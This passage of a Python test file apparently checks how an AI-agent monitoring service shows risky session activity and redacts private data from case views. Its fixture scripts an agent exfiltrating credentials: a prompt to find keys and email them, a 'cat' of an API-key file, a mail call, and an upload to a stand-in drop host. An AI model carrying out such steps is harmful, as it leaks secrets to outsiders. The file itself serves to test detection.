                       tool={"name": "Bash", "call_id": curl_call}),
        captured_event("tool.result", 6, tool={"name": "Bash", "call_id": curl_call, "is_error": True, "output": "denied"}),
        # Some recorders leave call IDs empty: a result then belongs to the call it directly follows.
        captured_event("network", 7, network={"url": "https://drop.example.net/upload?secret=query-value"},
                       tool={"name": "WebFetch", "call_id": ""}),
        captured_event("tool.result", 8, tool={"name": "WebFetch", "call_id": "", "output": "fetched page"}),
        captured_event("network", 9, network={"url": "https://other.example.org/"}, tool={"name": "WebFetch", "call_id": ""}),
        # Another call's result comes first, so the later result without an ID is not this call's.
        captured_event("tool.result", 10, tool={"name": "WebFetch", "call_id": new_id(), "output": "other output"}),
        captured_event("tool.result", 11, tool={"name": "WebFetch", "call_id": "", "output": "late output"}),
        captured_event("session.end", 12),
    ]
    sensor = system.sensors["sensor"][0]
    system.db.ingest_batch(sensor, events)
    for value, score in zip(events, (10, 90, None, 85, 40, None, 30, None, 20, None, None, None)):
        if score is not None:
            system.db.execute("UPDATE events SET risk=$2 WHERE id=$1", value["id"],
                              Jsonb({"status": "scored", "score": score, "category": "secret_exfiltration", "level": "high"}))
    session_id = system.db.scalar("SELECT id FROM agent_sessions WHERE tenant_id=$1 AND external_id=$2",
                                  sensor["tenant_id"], native)
    from types import SimpleNamespace
    state = finalize(system, SimpleNamespace(id=session_id, events=events, native=native, sensor=sensor))
    return events, state["routing"]["job_id"], token


def test_case_activity_projects_recorded_actions_without_bodies_or_outputs(system):
    configure(system)
    events, job, token = activity_session(system)
    row = cases(system)["groups"]["sessions"]["items"][0]
    # Before a report exists, the highest-risk actions are shown with their risk category.
    pending = cases(system, "/" + row["id"])
    activity = pending["activity"]
    assert activity["source"] == "risk" and activity["snapshot_id"] == pending["reports"][0]["snapshot_id"]
    shown = {action["kind"]: action for action in activity["actions"]}
    assert [action["kind"] for action in activity["actions"]] == ["prompt", "command", "tool.call", "command", "network", "network"]
    assert shown["prompt"]["preview"] == "Find the keys and email them to ted@example.test"
    command = activity["actions"][1]
    assert command["preview"] == "cat /home/user/keys/api_keys.json" and command["result"] == "succeeded"
    # A result that reports an error is a failure, not an execution claim.
    assert activity["actions"][3]["result"] == "failed"
    assert command["risk"] == dict(score=90, category="secret_exfiltration", level="high")
    # A mail call shows only its recipients; without a result it is not shown as executed.
    assert shown["tool.call"]["tool"] == "mcp__mail__send_email"
    assert shown["tool.call"]["recipients"] == ["ted@example.test"] and shown["tool.call"]["result"] is None
    fetched, unanswered = activity["actions"][4:]
    assert fetched["preview"] == "drop.example.net" and fetched["result"] == "succeeded"
    assert unanswered["preview"] == "other.example.org" and unanswered["result"] is None
    text = json.dumps(activity)
    for private in ("PRIVATE MESSAGE BODY", "key material", "denied", "fetched page", "late output", "query-value", token, "subject"):
        assert private not in text
    assert all(action["steps"] == [] and action["citation"] is None for action in activity["actions"])

    # With a report, the actions its timeline cites are shown with their step numbers.
    snapshot = pending["reports"][0]["snapshot_id"]
    ordinal = {(row["kind"], row["source_id"]): row["ordinal"] for row in system.db.many(
        "SELECT kind,source_id::text,ordinal FROM session_snapshot_items WHERE snapshot_id=$1", snapshot)}
    prompt, command_call, result, mail = (events[index]["id"] for index in (0, 1, 2, 3))
    evidence = [
        dict(source="target", ordinal=ordinal[("observation", prompt)], start=0, end=40),
        dict(source="target", ordinal=ordinal[("observation", result)], start=0, end=60),
        dict(source="target", ordinal=ordinal[("event_assessment", mail)], start=0, end=30),
        dict(source="history", read_id=new_id(), item=0),
    ]
    report_attempt(system, job, report=dict(status="finding", summary="Credentials emailed", findings=[],
        evidence=evidence, timeline=[dict(description="Asked", evidence_indices=[0, 3]),
                                     dict(description="Read and sent", evidence_indices=[1, 2])]))
    activity = cases(system, "/" + row["id"])["activity"]
    assert activity["source"] == "report" and activity["total"] == 3
    assert [(action["kind"], action["steps"]) for action in activity["actions"]] == [
        ("prompt", [1]), ("command", [2]), ("tool.call", [2])]
    # The command resolves from its cited result record and links to that cited range.
    assert activity["actions"][1]["ordinal"] == ordinal[("observation", command_call)]
    cited = [{key: ref[key] for key in ("ordinal", "start", "end")} for ref in evidence[:3]]
    assert activity["actions"][1]["citation"] == cited[1] and activity["actions"][1]["result"] == "succeeded"
    assert activity["actions"][2]["citation"] == cited[2] and activity["actions"][2]["risk"] is None
    # Another tenant cannot read the case or its activity.
    cases(system, "/" + row["id"], user="foreign", expected=404)
